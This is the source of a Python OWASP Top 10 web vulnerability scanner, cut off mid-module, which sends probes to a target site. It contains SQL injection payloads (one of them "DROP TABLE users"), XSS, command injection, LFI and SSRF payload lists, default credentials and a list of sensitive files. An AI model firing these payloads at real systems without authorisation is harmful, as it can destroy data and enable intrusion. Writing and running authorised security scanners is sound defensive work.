#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════╗
║              OWASP Top 10 Web Vulnerability Scanner              ║
║                         by Kandeel                               ║
║                          v2.0.0                                  ║
╠══════════════════════════════════════════════════════════════════╣
║  Covers: A01-A10 (2021 Edition)                                  ║
║  Output: Terminal + HTML Report + JSON                           ║
║  Usage:  python3 scanner.py -u https://target.com               ║
╚══════════════════════════════════════════════════════════════════╝

Legal Notice:
  Only use against systems you own or have written permission to test.
  Unauthorized scanning may violate laws.
"""

import argparse
import base64
import concurrent.futures
import hashlib
import html
import json
import os
import re
import socket
import ssl
import sys
import time
import urllib.parse
import warnings
from collections import defaultdict
from datetime import datetime
from typing import Dict, List, Optional, Tuple

import requests
import urllib3
from bs4 import BeautifulSoup
from colorama import Fore, Back, Style, init

# ── Silence SSL noise ────────────────────────────────────────────────────────
warnings.filterwarnings("ignore")
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
init(autoreset=True)


# ══════════════════════════════════════════════════════════════════════════════
#  CONSTANTS
# ══════════════════════════════════════════════════════════════════════════════

VERSION = "2.0.0"

SEVERITY_COLORS = {
    "CRITICAL": Fore.RED + Style.BRIGHT,
    "HIGH":     Fore.MAGENTA + Style.BRIGHT,
    "MEDIUM":   Fore.YELLOW + Style.BRIGHT,
    "LOW":      Fore.CYAN,
    "INFO":     Fore.WHITE,
}

SEVERITY_ORDER = {"CRITICAL": 5, "HIGH": 4, "MEDIUM": 3, "LOW": 2, "INFO": 1}

CVSS_MAP = {
    "CRITICAL": "9.0-10.0",
    "HIGH":     "7.0-8.9",
    "MEDIUM":   "4.0-6.9",
    "LOW":      "0.1-3.9",
    "INFO":     "0.0",
}

OWASP_REFS = {
    "A01": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/",
    "A02": "https://owasp.org/Top10/A02_2021-Cryptographic_Failures/",
    "A03": "https://owasp.org/Top10/A03_2021-Injection/",
    "A04": "https://owasp.org/Top10/A04_2021-Insecure_Design/",
    "A05": "https://owasp.org/Top10/A05_2021-Security_Misconfiguration/",
    "A06": "https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/",
    "A07": "https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/",
    "A08": "https://owasp.org/Top10/A08_2021-Software_and_Data_Integrity_Failures/",
    "A09": "https://owasp.org/Top10/A09_2021-Security_Logging_and_Monitoring_Failures/",
    "A10": "https://owasp.org/Top10/A10_2021-Server_Side_Request_Forgery/",
}

DEFAULT_HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    ),
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate",
    "Connection": "keep-alive",
}

# ── Payload databases ────────────────────────────────────────────────────────

SQLI_ERROR_SIGNATURES = [
    r"SQL syntax.*?MySQL",          r"Warning.*?mysqli?",
    r"MySQLSyntaxErrorException",   r"valid MySQL result",
    r"check the manual that (corresponds|fits) your MySQL",
    r"PostgreSQL.*?ERROR",          r"Warning.*?pg_",
    r"valid PostgreSQL result",     r"Npgsql\.",
    r"PG::SyntaxError:",            r"org\.postgresql\.util\.PSQLException",
    r"ERROR:\s+syntax error at or near",
    r"SQLite.*?error",              r"SQLite3::Exception",
    r"SQLITE_ERROR",                r"System\.Data\.SQLite\.SQLiteException",
    r"Driver.*? SQL[\-\_ ]*Server", r"OLE DB.*? SQL Server",
    r"\bSQL Server[^&lt;&gt;]+Driver",  r"Warning.*?\W(mssql|sqlsrv)_",
    r"\bSQL Server[^&lt;&gt;]+[0-9a-fA-F]{8}",
    r"ORA-[0-9][0-9][0-9][0-9]",   r"Oracle error",
    r"Oracle.*?Driver",             r"Warning.*?\Woci_",
    r"Microsoft Access (\d+ )?Driver",
    r"JET Database Engine",         r"Access Database Engine",
    r"ODBC SQL Server Driver",      r"SQLErrorCode",
    r"com\.mysql\.jdbc\.exceptions",r"java\.sql\.SQLException",
    r"Hibernate.*?exception",       r"org\.hibernate\.exception",
]

SQLI_PAYLOADS = [
    # Error triggers
    "'",  "''",  '\\',  '`',
    # Login bypass
    "' OR '1'='1",  "' OR 1=1--",  "admin'--",  "' OR 1=1#",
    "admin' OR '1'='1'--",  "') OR ('1'='1",
    # UNION probes
    "' UNION SELECT NULL--",  "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    # Boolean
    "' AND 1=1--",  "' AND 1=2--",
    # Time-based
    "' AND SLEEP(3)--",  "'; WAITFOR DELAY '0:0:3'--",
    "' AND pg_sleep(3)--",  "' OR SLEEP(3)--",
    # Stack
    "'; DROP TABLE users--",
]

XSS_PAYLOADS = [
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '<img src=x onerror=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    '<svg/onload=alert(1)>',
    'javascript:alert(1)',
    '<body onload=alert(1)>',
    '{{7*7}}',  # Template injection probe
    '${7*7}',
    '<iframe src="javascript:alert(1)">',
]

CMDI_PAYLOADS = [
    '; id',  '| id',  '`id`',  '$(id)',
    '; whoami',  '| whoami',
    '; cat /etc/passwd',
    '&& id',  '|| id',
    '; sleep 3',  '| sleep 3',  '`sleep 3`',
]

LFI_PAYLOADS = [
    '../../../etc/passwd',
    '../../../../etc/passwd',
    '../../../../../etc/passwd',
    '../../../../../../etc/passwd',
    '../' * 7 + 'etc/passwd',
    '....//....//....//etc/passwd',
    '..%2F..%2F..%2Fetc%2Fpasswd',
    '..%252F..%252F..%252Fetc%252Fpasswd',
    '/etc/passwd',
    'file:///etc/passwd',
    'php://filter/read=convert.base64-encode/resource=index.php',
    'expect://id',
    'data://text/plain,<?php echo shell_exec("id");?>',
    '/proc/self/environ',
    '/var/log/apache2/access.log',
    'C:\\Windows\\System32\\drivers\\etc\\hosts',
    '..\\..\\..\\Windows\\System32\\drivers\\etc\\hosts',
]

SSRF_PAYLOADS = [
    'http://127.0.0.1',
    'http://localhost',
    'http://0.0.0.0',
    'http://[::1]',
    'http://0177.0.0.1',       # Octal bypass
    'http://2130706433',       # Decimal bypass
    'http://169.254.169.254/latest/meta-data/',   # AWS
    'http://169.254.169.254/computeMetadata/v1/', # GCP
    'http://100.100.100.200/latest/meta-data/',   # Alibaba
    'http://192.168.1.1',
    'http://10.0.0.1',
    'http://172.16.0.1',
    'file:///etc/passwd',
    'dict://127.0.0.1:11211/stats',
    'gopher://127.0.0.1:6379/_PING',
]

ADMIN_PATHS = [
    '/admin', '/admin/', '/administrator', '/administrator/',
    '/admin.php', '/admin.html', '/admin/login', '/admin/login.php',
    '/adminpanel', '/admin_panel', '/admin-panel',
    '/panel', '/panel/', '/control', '/controlpanel',
    '/dashboard', '/dashboard/', '/manage', '/management',
    '/console', '/console/', '/webadmin', '/wp-admin',
    '/phpmyadmin', '/phpmyadmin/', '/pma', '/myadmin',
    '/manager', '/manager/', '/admin/index', '/admin/index.php',
    '/superadmin', '/siteadmin', '/backend',
    '/api/admin', '/api/v1/admin', '/api/admin/users',
    '/user/admin', '/users/admin', '/secure', '/private',
]

SENSITIVE_FILES = [
    '/.env', '/.env.local', '/.env.production', '/.env.backup',
    '/config.php', '/config.yml', '/config.yaml', '/config.json',
    '/configuration.php', '/settings.php', '/database.php',
    '/.git/config', '/.git/HEAD', '/.git/COMMIT_EDITMSG',
    '/.svn/entries', '/.hg/hgrc',
    '/web.config', '/Web.config', '/WEB-INF/web.xml',
    '/phpinfo.php', '/info.php', '/test.php', '/debug.php',
    '/.htaccess', '/.htpasswd',
    '/robots.txt', '/sitemap.xml',
    '/server-status', '/server-info',
    '/backup.sql', '/backup.zip', '/database.sql', '/db.sql',
    '/dump.sql', '/backup.tar.gz', '/site.tar.gz',
    '/wp-config.php', '/wp-config.php.bak',
    '/composer.json', '/composer.lock',
    '/package.json', '/yarn.lock',
    '/Dockerfile', '/docker-compose.yml',
    '/.dockerenv', '/Makefile',
    '/id_rsa', '/id_dsa', '/.ssh/id_rsa',
    '/credentials', '/credentials.json', '/secrets.json',
    '/api/swagger.json', '/api-docs', '/swagger.json',
    '/swagger/v1/swagger.json', '/openapi.json',
]

DEFAULT_CREDS = [
    ('admin',         'admin'),
    ('admin',         'password'),
    ('admin',         'Password1'),
    ('admin',         '123456'),
    ('admin',         'admin123'),
    ('administrator', 'administrator'),
    ('administrator', 'password'),
    ('root',          'root'),
    ('root',          'toor'),
    ('root',          'password'),
    ('guest',         'guest'),
    ('test',          'test'),
    ('demo',          'demo'),
    ('admin',         ''),
    ('',              ''),
    ('admin',         'letmein'),
    ('admin',         'qwerty'),
    ('user',          'user'),
    ('tomcat',        'tomcat'),
    ('tomcat',        's3cret'),
]

SEC_HEADERS = {
    'Strict-Transport-Security':       'Missing HSTS - allows downgrade attacks',
    'Content-Security-Policy':         'Missing CSP - XSS not mitigated at header level',
    'X-Frame-Options':                 'Missing clickjacking protection',
    'X-Content-Type-Options':          'Missing MIME-sniffing protection',
    'Referrer-Policy':                 'Missing referrer policy - may leak sensitive URLs',
    'Permissions-Policy':              'Missing permissions policy',
    'X-XSS-Protection':                'Missing legacy XSS protection header',
    'Cache-Control':                   'Missing cache-control header',
}

COOKIE_FLAGS = {
    'Secure':   'Cookie missing Secure flag - sent over HTTP',
    'HttpOnly': 'Cookie missing HttpOnly flag - accessible via JavaScript',
    'SameSite': 'Cookie missing SameSite flag - CSRF risk',
}


# ══════════════════════════════════════════════════════════════════════════════
#  FINDING DATA CLASS
# ══════════════════════════════════════════════════════════════════════════════

class Finding:
    """Represents a single vulnerability finding."""

    _id_counter = 0

    def __init__(
        self,
        owasp_code:  str,
        category:    str,
        severity:    str,
        title:       str,
        description: str,
        evidence:    str = "",
        url:         str = "",
        parameter:   str = "",
        payload:     str = "",
        remediation: str = "",
        cwe:         str = "",
    ):
        Finding._id_counter += 1
        self.id          = Finding._id_counter
        self.owasp_code  = owasp_code
        self.category    = category
        self.severity    = severity.upper()
        self.title       = title
        self.description = description
        self.evidence    = evidence
        self.url         = url
        self.parameter   = parameter
        self.payload     = payload
        self.remediation = remediation
        self.cwe         = cwe
        self.timestamp   = datetime.now().strftime("%H:%M:%S")
        self.cvss_range  = CVSS_MAP.get(self.severity, "N/A")

    def to_dict(self) -> dict:
        return {
            "id":          self.id,
            "owasp_code":  self.owasp_code,
            "category":    self.category,
            "severity":    self.severity,
            "title":       self.title,
            "description": self.description,
            "evidence":    self.evidence,
            "url":         self.url,
            "parameter":   self.parameter,
            "payload":     self.payload,
            "remediation": self.remediation,
            "cwe":         self.cwe,
            "cvss_range":  self.cvss_range,
            "timestamp":   self.timestamp,
        }


# ══════════════════════════════════════════════════════════════════════════════
#  PRINTER / LOGGER
# ══════════════════════════════════════════════════════════════════════════════

class Printer:
    """Handles all terminal output formatting."""

    LOCK = __import__("threading").Lock()

    @staticmethod
    def _ts():
        return Fore.WHITE + f"[{datetime.now().strftime('%H:%M:%S')}]" + Style.RESET_ALL

    @staticmethod
    def banner(target: str, threads: int):
        print(f"""
{Fore.CYAN + Style.BRIGHT}
 ██████╗ ██╗    ██╗ █████╗ ███████╗██████╗       ███████╗ ██████╗ █████╗ ███╗   ██╗
██╔═══██╗██║    ██║██╔══██╗██╔════╝██╔══██╗      ██╔════╝██╔════╝██╔══██╗████╗  ██║
██║   ██║██║ █╗ ██║███████║███████╗██████╔╝      ███████╗██║     ███████║██╔██╗ ██║
██║   ██║██║███╗██║██╔══██║╚════██║██╔═══╝       ╚════██║██║     ██╔══██║██║╚██╗██║
╚██████╔╝╚███╔███╔╝██║  ██║███████║██║           ███████║╚██████╗██║  ██║██║ ╚████║
 ╚═════╝  ╚══╝╚══╝ ╚═╝  ╚═╝╚══════╝╚═╝           ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
{Style.RESET_ALL}
{Fore.WHITE}  OWASP Top 10 (2021) Web Vulnerability Scanner  •  v{VERSION}
{Fore.YELLOW}  Author: Kandeel  •  github.com/lambo7  •  Educational Use Only
{Style.RESET_ALL}
{Fore.WHITE + Style.BRIGHT}{'─'*70}{Style.RESET_ALL}
  {Fore.CYAN}Target  :{Style.RESET_ALL} {target}
  {Fore.CYAN}Threads :{Style.RESET_ALL} {threads}
  {Fore.CYAN}Started :{Style.RESET_ALL} {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
{Fore.WHITE + Style.BRIGHT}{'─'*70}{Style.RESET_ALL}
""")

    @staticmethod
    def section(code: str, name: str):
        with Printer.LOCK:
            print(f"\n{Fore.BLUE + Style.BRIGHT}╔{'═'*68}╗")
            print(f"║  [{code}] {name:<60}║")
            print(f"╚{'═'*68}╝{Style.RESET_ALL}")

    @staticmethod
    def finding(f: Finding):
        col = SEVERITY_COLORS.get(f.severity, Fore.WHITE)
        with Printer.LOCK:
            print(f"  {col}[{f.severity:^8}]{Style.RESET_ALL}  {f.title}")
            if f.url:
                print(f"  {'':10}  {Fore.WHITE}URL      : {f.url}{Style.RESET_ALL}")
            if f.parameter:
                print(f"  {'':10}  {Fore.WHITE}Parameter: {f.parameter}{Style.RESET_ALL}")
            if f.payload:
                payload_disp = f.payload[:80] + "…" if len(f.payload) > 80 else f.payload
                print(f"  {'':10}  {Fore.GREEN}Payload  : {payload_disp}{Style.RESET_ALL}")
            if f.evidence:
                ev = f.evidence[:120] + "…" if len(f.evidence) > 120 else f.evidence
                print(f"  {'':10}  {Fore.YELLOW}Evidence : {ev}{Style.RESET_ALL}")

    @staticmethod
    def info(msg: str):
        with Printer.LOCK:
            print(f"  {Fore.CYAN}[*]{Style.RESET_ALL} {msg}")

    @staticmethod
    def ok(msg: str):
        with Printer.LOCK:
            print(f"  {Fore.GREEN}[+]{Style.RESET_ALL} {msg}")

    @staticmethod
    def warn(msg: str):
        with Printer.LOCK:
            print(f"  {Fore.YELLOW}[!]{Style.RESET_ALL} {msg}")

    @staticmethod
    def error(msg: str):
        with Printer.LOCK:
            print(f"  {Fore.RED}[-]{Style.RESET_ALL} {msg}")


# ══════════════════════════════════════════════════════════════════════════════
#  HTTP CLIENT WRAPPER
# ══════════════════════════════════════════════════════════════════════════════

class HttpClient:
    """Thread-safe HTTP client with retry logic."""

    def __init__(self, cookies: dict = None, timeout: int = 10, proxy: str = None):
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update(DEFAULT_HEADERS)
        self.session.verify = False
        if cookies:
            self.session.cookies.update(cookies)
        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}

    def get(self, url: str, params: dict = None, **kwargs) -> Optional[requests.Response]:
        try:
            return self.session.get(
                url, params=params, timeout=self.timeout,
                allow_redirects=True, **kwargs
            )
        except requests.exceptions.Timeout:
            return None
        except Exception:
            return None

    def post(self, url: str, data: dict = None, json_data: dict = None, **kwargs) -> Optional[requests.Response]:
        try:
            return self.session.post(
                url, data=data, json=json_data, timeout=self.timeout,
                allow_redirects=True, **kwargs
            )
        except requests.exceptions.Timeout:
            return None
        except Exception:
            return None

    def timed_get(self, url: str, params: dict = None) -> Tuple[Optional[requests.Response], float]:
        """Returns (response, elapsed_seconds)."""
        start = time.time()
        resp = self.get(url, params=params)
        return resp, time.time() - start

    def timed_post(self, url: str, data: dict = None) -> Tuple[Optional[requests.Response], float]:
        start = time.time()
        resp = self.post(url, data=data)
        return resp, time.time() - start

    def head(self, url: str) -> Optional[requests.Response]:
        try:
            return self.session.head(url, timeout=self.timeout, allow_redirects=True)
        except Exception:
            return None


# ══════════════════════════════════════════════════════════════════════════════
#  BASE MODULE
# ══════════════════════════════════════════════════════════════════════════════

class BaseModule:
    """Every check module inherits this."""

    def __init__(self, http: HttpClient, target: str, findings: list):
        self.http     = http
        self.target   = target.rstrip("/")
        self.findings = findings

    def add(self, **kwargs):
        f = Finding(**kwargs)
        self.findings.append(f)
        Printer.finding(f)
        return f

    def url(self, path: str) -> str:
        return self.target + path

    def _base_resp(self) -> Optional[requests.Response]:
        return self.http.get(self.target)

    def run(self):
        raise NotImplementedError


# ══════════════════════════════════════════════════════════════════════════════
#  A01 — BROKEN ACCESS CONTROL
# ══════════════════════════════════════════════════════════════════════════════

class A01_BrokenAccessControl(BaseModule):

    def run(self):
        Printer.section("A01", "Broken Access Control")
        self._check_admin_panels()
        self._check_path_traversal()
        self._check_http_method_bypass()
        self._check_idor_patterns()
        self._check_sensitive_param_tampering()

    # ── Admin panels ──────────────────────────────────────────────────────────
    def _check_admin_panels(self):
        Printer.info("Probing admin paths …")
        found = []
        with concurrent.futures.ThreadPoolExecutor(max_workers=15) as pool:
            future_map = {
                pool.submit(self.http.get, self.url(p)): p
                for p in ADMIN_PATHS
            }
            for future in concurrent.futures.as_completed(future_map):
                path = future_map[future]
                resp = future.result()
                if resp is None:
                    continue
                if resp.status_code == 200 and len(resp.text) > 200:
                    found.append((path, resp.status_code, "Accessible (200)"))
                    self.add(
                        owasp_code="A01", category="Broken Access Control",
                        severity="HIGH", cwe="CWE-285",
                        title=f"Exposed Admin Panel: {path}",
                        description="Admin panel accessible without authentication.",
                        evidence=f"HTTP 200 — {len(resp.text)} bytes",
                        url=self.url(path),
                        remediation="Restrict admin paths via IP allowlist or strong authentication.",
                    )
                elif resp.status_code == 403:
                    self.add(
                        owasp_code="A01", category="Broken Access Control",
                        severity="LOW", cwe="CWE-284",
                        title=f"Hidden Admin Path Detected (403): {path}",
                        description="Path exists but returns 403 — may be bypassable.",
                        url=self.url(path),
                        remediation="Verify 403 cannot be bypassed via header manipulation.",
                    )

    # ── Path traversal ────────────────────────────────────────────────────────
    def _check_path_traversal(self):
        Printer.info("Testing path traversal …")
        base_resp = self._base_resp()
        if base_resp is None:
            return

        soup = BeautifulSoup(base_resp.text, "html.parser")

        # Collect file/download parameters from page links
        param_urls = set()
        for a in soup.find_all("a", href=True):
            href = a["href"]
            full = urllib.parse.urljoin(self.target, href)
            parsed = urllib.parse.urlparse(full)
            qs = urllib.parse.parse_qs(parsed.query)
            for param in qs:
                if any(k in param.lower() for k in ["file", "path", "doc", "read", "load", "page", "name", "img", "template"]):
                    param_urls.add((full, param))

        # Also probe common download endpoints directly
        for param in ("file", "path", "doc", "page", "template", "include"):
            for payload in LFI_PAYLOADS[:6]:
                test_url = f"{self.target}/?{param}={urllib.parse.quote(payload)}"
                resp = self.http.get(test_url)
                if resp and self._is_lfi_hit(resp.text):
                    self.add(
                        owasp_code="A01", category="Broken Access Control",
                        severity="CRITICAL", cwe="CWE-22",
                        title="Path Traversal / Local File Inclusion (LFI)",
                        description="Parameter allows reading files outside webroot.",
                        url=test_url, parameter=param, payload=payload,
                        evidence=resp.text[:200],
                        remediation="Validate and sanitize file paths. Use allowlists, not blocklists.",
                    )
                    return

        for (page_url, param) in list(param_urls)[:10]:
            for payload in LFI_PAYLOADS[:8]:
                parsed = urllib.parse.urlparse(page_url)
                qs = urllib.parse.parse_qs(parsed.query)
                qs[param] = [payload]
                new_qs = urllib.parse.urlencode(qs, doseq=True)
                test_url = parsed._replace(query=new_qs).geturl()
                resp = self.http.get(test_url)
                if resp and self._is_lfi_hit(resp.text):
                    self.add(
                        owasp_code="A01", category="Broken Access Control",
                        severity="CRITICAL", cwe="CWE-22",
                        title="Path Traversal / Local File Inclusion (LFI)",
                        description="Parameter allows reading files outside webroot.",
                        url=test_url, parameter=param, payload=payload,
                        evidence=resp.text[:200],
                        remediation="Validate and sanitize file paths.",
                    )
                    return

    def _is_lfi_hit(self, text: str) -> bool:
        return bool(re.search(
            r'root:[x*]:0:0|bin:.*:/bin|nobody:.*:/|'
            r'\[drivers\]|Windows IP|boot\.ini|WINDOWS\\system32',
            text, re.IGNORECASE
        ))

    # ── HTTP method bypass ────────────────────────────────────────────────────
    def _check_http_method_bypass(self):
        Printer.info("Testing HTTP method override bypass …")
        test_paths = ['/admin', '/dashboard', '/panel']
        override_headers = [
            "X-HTTP-Method-Override",
            "X-Method-Override",
            "X-Original-URL",
            "X-Rewrite-URL",
        ]
        for path in test_paths:
            url = self.url(path)
            for hdr in override_headers:
                try:
                    resp = self.http.session.post(
                        url,
                        headers={hdr: "GET"},
                        timeout=self.http.timeout
                    )
                    if resp and resp.status_code == 200 and len(resp.text) > 300:
                        self.add(
                            owasp_code="A01", category="Broken Access Control",
                            severity="HIGH", cwe="CWE-284",
                            title=f"HTTP Method Override Bypass ({hdr})",
                            description=f"Access to {path} possible via method override header.",
                            url=url, parameter=hdr,
                            remediation="Ignore X-HTTP-Method-Override headers in production.",
                        )
                        break
                except Exception:
                    pass

    # ── IDOR pattern detection ────────────────────────────────────────────────
    def _check_idor_patterns(self):
        Printer.info("Detecting IDOR-susceptible parameters …")
        base_resp = self._base_resp()
        if not base_resp:
            return
        soup = BeautifulSoup(base_resp.text, "html.parser")
        id_params = set()
        id_re = re.compile(r'[?&](id|user_id|account|profile|doc|order|invoice|file_id)=(\d+)', re.I)
        for a in soup.find_all("a", href=True):
            m = id_re.search(a["href"])
            if m:
                id_params.add((urllib.parse.urljoin(self.target, a["href"]), m.group(1), m.group(2)))
        for (link, param, orig_id) in list(id_params)[:5]:
            for test_id in ["1", "2", "0", "100"]:
                if test_id == orig_id:
                    continue
                test_url = re.sub(
                    rf'([?&]{param}=)\d+', rf'\g<1>{test_id}', link
                )
                resp = self.http.get(test_url)
                if resp and resp.status_code == 200:
                    self.add(
                        owasp_code="A01", category="Broken Access Control",
                        severity="HIGH", cwe="CWE-639",
                        title=f"Potential IDOR — Parameter '{param}'",
                        description=f"Changing {param} to {test_id} returned HTTP 200.",
                        url=test_url, parameter=param,
                        evidence=f"Original ID={orig_id}, tested ID={test_id}, both returned 200",
                        remediation="Enforce object-level authorization. Validate user owns resource.",
                    )
                    break

    # ── Sensitive parameter tampering ─────────────────────────────────────────
    def _check_sensitive_param_tampering(self):
        Printer.info("Testing privilege parameter tampering …")
        priv_params = {
            "admin": ["true", "1", "yes"],
            "role":  ["admin", "administrator", "superuser", "root"],
            "debug": ["true", "1"],
            "test":  ["true", "1"],
        }
        for param, values in priv_params.items():
            for val in values:
                resp = self.http.get(self.target, params={param: val})
                if resp and resp.status_code == 200:
                    if any(kw in resp.text.lower() for kw in ["admin panel", "dashboard", "manage users", "delete user"]):
                        self.add(
                            owasp_code="A01", category="Broken Access Control",
                            severity="HIGH", cwe="CWE-284",
                            title=f"Privilege Escalation via URL Parameter: {param}={val}",
                            description="Setting a privileged parameter unlocks admin functionality.",
                            url=self.target, parameter=f"{param}={val}",
                            remediation="Never trust client-supplied privilege parameters.",
                        )


# ══════════════════════════════════════════════════════════════════════════════
#  A02 — CRYPTOGRAPHIC FAILURES
# ══════════════════════════════════════════════════════════════════════════════

class A02_CryptographicFailures(BaseModule):

    def run(self):
        Printer.section("A02", "Cryptographic Failures")
        self._check_http()
        self._check_tls()
        self._check_sensitive_in_response()
        self._check_cookie_flags()

    def _check_http(self):
        Printer.info("Checking protocol security …")
        parsed = urllib.parse.urlparse(self.target)
        if parsed.scheme == "http":
            self.add(
                owasp_code="A02", category="Cryptographic Failures",
                severity="HIGH", cwe="CWE-319",
                title="Plaintext HTTP Protocol (No TLS)",
                description="Site transmits data unencrypted over HTTP.",
                url=self.target,
                remediation="Force HTTPS site-wide and set HSTS header.",
            )
        else:
            # Test HTTP redirect
            http_url = self.target.replace("https://", "http://", 1)
            resp = self.http.session.get(http_url, timeout=5, allow_redirects=False)
            if resp and resp.status_code not in [301, 302, 307, 308]:
                self.add(
                    owasp_code="A02", category="Cryptographic Failures",
                    severity="MEDIUM", cwe="CWE-319",
                    title="HTTP Not Redirected to HTTPS",
                    description="HTTP requests are not automatically redirected to HTTPS.",
                    url=http_url,
                    remediation="Configure server to redirect all HTTP to HTTPS (301).",
                )

    def _check_tls(self):
        Printer.info("Checking TLS configuration …")
        parsed = urllib.parse.urlparse(self.target)
        hostname = parsed.hostname
        port = parsed.port or 443
        if parsed.scheme != "https":
            return

        # Check certificate validity
        try:
            ctx = ssl.create_default_context()
            with socket.create_connection((hostname, port), timeout=8) as sock:
                with ctx.wrap_socket(sock, server_hostname=hostname) as ssock:
                    cert = ssock.getpeercert()
                    tls_version = ssock.version()
                    cipher = ssock.cipher()

                    # Check expiry
                    not_after_str = cert.get("notAfter", "")
                    if not_after_str:
                        not_after = ssl.cert_time_to_seconds(not_after_str)
                        days_left = (not_after - time.time()) / 86400
                        if days_left < 0:
                            self.add(
                                owasp_code="A02", category="Cryptographic Failures",
                                severity="CRITICAL", cwe="CWE-298",
                                title="SSL/TLS Certificate Expired",
                                description=f"Certificate expired {abs(int(days_left))} days ago.",
                                url=self.target,
                                remediation="Renew the TLS certificate immediately.",
                            )
                        elif days_left < 30:
                            self.add(
                                owasp_code="A02", category="Cryptographic Failures",
                                severity="MEDIUM", cwe="CWE-298",
                                title=f"SSL Certificate Expires in {int(days_left)} Days",
                                description="Certificate expiring soon — renewal needed.",
                                url=self.target,
                                remediation="Renew TLS certificate before expiry.",
                            )

                    if tls_version in ("TLSv1", "TLSv1.1", "SSLv2", "SSLv3"):
                        self.add(
                            owasp_code="A02", category="Cryptographic Failures",
                            severity="HIGH", cwe="CWE-326",
                            title=f"Weak TLS Version: {tls_version}",
                            description="Outdated TLS version with known vulnerabilities.",
                            evidence=f"Negotiated: {tls_version}",
                            url=self.target,
                            remediation="Disable TLS 1.0/1.1. Use TLS 1.2 minimum, prefer TLS 1.3.",
                        )
                    else:
                        Printer.ok(f"TLS {tls_version} — Cipher: {cipher[0]}")

        except ssl.SSLCertVerificationError as e:
            self.add(
                owasp_code="A02", category="Cryptographic Failures",
                severity="HIGH", cwe="CWE-295",
                title="Invalid / Untrusted TLS Certificate",
                description=f"Certificate validation failed: {e}",
                url=self.target,
                remediation="Use a certificate from a trusted CA.",
            )
        except Exception:
            pass

    def _check_sensitive_in_response(self):
        Printer.info("Scanning response for sensitive data exposure …")
        resp = self._base_resp()
        if not resp:
            return

        patterns = {
            "Password in HTML":      r'(?i)(password|passwd|pwd)\s*[=:]\s*["\']?[^\s"\'<>]{6,}',
            "API Key / Token":       r'(?i)(api[_-]?key|api[_-]?token|access[_-]?token|secret[_-]?key)\s*[=:]\s*["\']?[A-Za-z0-9+/=_\-]{16,}',
            "AWS Access Key":        r'AKIA[0-9A-Z]{16}',
            "Private Key Header":    r'-----BEGIN (RSA |EC |DSA )?PRIVATE KEY-----',
            "Email Address Leak":    r'[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}',
            "Internal IP Address":   r'\b(10\.\d+\.\d+\.\d+|172\.(1[6-9]|2\d|3[01])\.\d+\.\d+|192\.168\.\d+\.\d+)\b',
            "Hardcoded Credentials": r'(?i)(username|user|login)\s*[=:]\s*["\']?(admin|root|administrator|sa)\b',
        }

        for name, pattern in patterns.items():
            match = re.search(pattern, resp.text)
            if match:
                snippet = match.group(0)[:100]
                sev = "CRITICAL" if "Key" in name or "Password" in name else "MEDIUM"
                self.add(
                    owasp_code="A02", category="Cryptographic Failures",
                    severity=sev, cwe="CWE-312",
                    title=f"Sensitive Data Exposure in Response: {name}",
                    description="Sensitive information found in HTTP response body.",
                    evidence=snippet, url=self.target,
                    remediation="Never include sensitive data in HTML output. Use server-side storage.",
                )

    def _check_cookie_flags(self):
        Printer.info("Checking cookie security flags …")
        resp = self._base_resp()
        if not resp:
            return
        for cookie in resp.cookies:
            missing = []
            if not cookie.secure:
                missing.append("Secure")
            if not cookie.has_nonstandard_attr("HttpOnly"):
                missing.append("HttpOnly")
            samesite = cookie.has_nonstandard_attr("SameSite")
            if not samesite:
                missing.append("SameSite")
            if missing:
                self.add(
                    owasp_code="A02", category="Cryptographic Failures",
                    severity="MEDIUM", cwe="CWE-614",
                    title=f"Cookie '{cookie.name}' Missing Flags: {', '.join(missing)}",
                    description="Cookie lacks security flags — vulnerable to session hijacking.",
                    evidence=f"Cookie: {cookie.name}; Missing: {missing}",
                    url=self.target,
                    remediation=f"Add {', '.join(missing)} flags to cookie '{cookie.name}'.",
                )


# ══════════════════════════════════════════════════════════════════════════════
#  A03 — INJECTION
# ══════════════════════════════════════════════════════════════════════════════

class A03_Injection(BaseModule):

    def run(self):
        Printer.section("A03", "Injection")
        self._crawl_and_test()

    def _crawl_and_test(self):
        Printer.info("Crawling forms and parameters …")
        base_resp = self._base_resp()
        if not base_resp:
            return

        soup = BeautifulSoup(base_resp.text, "html.parser")
        injectable_endpoints = self._collect_endpoints(soup, base_resp.url)

        Printer.info(f"Found {len(injectable_endpoints)} injectable points to test …")

        for ep in injectable_endpoints[:20]:
            self._test_sqli(ep)
            self._test_xss(ep)
            self._test_cmdi(ep)

    def _collect_endpoints(self, soup, base_url: str) -> list:
        """Return list of dicts: {url, method, params}."""
        endpoints = []

        # URL parameters
        parsed = urllib.parse.urlparse(base_url)
        qs = urllib.parse.parse_qs(parsed.query)
        if qs:
            for param in qs:
                endpoints.append({
                    "url": base_url, "method": "GET",
                    "params": qs, "target_param": param,
                })

        # Forms
        for form in soup.find_all("form"):
            action = form.get("action", "")
            method = form.get("method", "GET").upper()
            form_url = urllib.parse.urljoin(base_url, action) if action else base_url
            inputs = {}
            for inp in form.find_all(["input", "textarea", "select"]):
                name = inp.get("name")
                if name:
                    inputs[name] = inp.get("value", "test")
            if inputs:
                for target_param in inputs:
                    endpoints.append({
                        "url": form_url, "method": method,
                        "params": inputs, "target_param": target_param,
                    })

        # Links with query params
        for a in soup.find_all("a", href=True):
            full = urllib.parse.urljoin(self.target, a["href"])
            if not full.startswith(self.target):
                continue
            parsed = urllib.parse.urlparse(full)
